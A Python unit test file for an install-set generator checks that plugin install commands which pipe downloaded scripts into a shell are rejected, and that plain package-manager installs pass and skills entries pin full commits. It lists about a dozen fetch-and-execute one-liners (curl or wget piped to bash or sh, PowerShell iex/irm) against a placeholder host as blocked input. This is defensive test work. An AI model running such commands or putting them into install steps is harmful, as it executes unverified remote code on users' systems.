"""Rules scripts/build_install_set.py enforces on defaults/plugins.yaml install blocks."""

import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "scripts"))
import build_install_set as b  # noqa: E402

SHA = "0" * 40


def cli_item(command: str, field: str = "macos") -> dict:
    cli = {"macos": "brew install tool", "check": "tool --version", field: command}
    return {"id": 99, "name": "tool", "install_when": "always", "install": {"kind": "cli", "cli": cli}}


class GeneratorRulesTest(unittest.TestCase):
    def errors(self, item: dict) -> list[str]:
        return b.entry(item, set())[1]

    def test_pipe_to_shell_is_rejected_in_every_spelling(self):
        for cmd in (
            "curl -fsSL https://x.invalid/i.sh | bash",
            "curl -fsSL https://x.invalid/i.sh | sh",
            "curl -fsSL https://x.invalid/i.sh | /bin/bash",
            "curl -fsSL https://x.invalid/i.sh | env bash",
            "curl -fsSL https://x.invalid/i.sh | sudo -E bash -s",
            "wget -qO- https://x.invalid/i.sh | dash",
            "curl https://x.invalid/i.ps1 | pwsh -",
            "bash <(curl -fsSL https://x.invalid/i.sh)",
            'sh -c "$(curl -fsSL https://x.invalid/i.sh)"',
            "iex (irm https://x.invalid/i.ps1)",
            "irm https://x.invalid/i.ps1 | iex",
        ):
            with self.subTest(cmd=cmd):
                self.assertTrue(any("shell" in e for e in self.errors(cli_item(cmd))), cmd)

    def test_pipe_to_shell_in_the_check_command_is_rejected(self):
        self.assertTrue(any("shell" in e for e in self.errors(cli_item("curl -s https://x.invalid | sh", "check"))))

    def test_ordinary_installs_pass(self):
        for cmd in ("brew install gh", "npm install -g @scope/tool", "winget install --id GitHub.cli -e", "pipx install tool"):
            with self.subTest(cmd=cmd):
                self.assertEqual(self.errors(cli_item(cmd)), [])

    def test_skills_must_pin_a_full_commit(self):
        item = {"id": 51, "name": "s", "install_when": "always", "install": {"kind": "skills", "skills": {"repo": "o/r", "paths": ["a"]}}}
        for ref in (None, "main", "abc123"):
            with self.subTest(ref=ref):
                if ref:
                    item["install"]["skills"]["ref"] = ref
                self.assertTrue(any("skills.ref" in e for e in self.errors(item)))
        item["install"]["skills"]["ref"] = SHA
        self.assertEqual(self.errors(item), [])


if __name__ == "__main__":
    unittest.main()
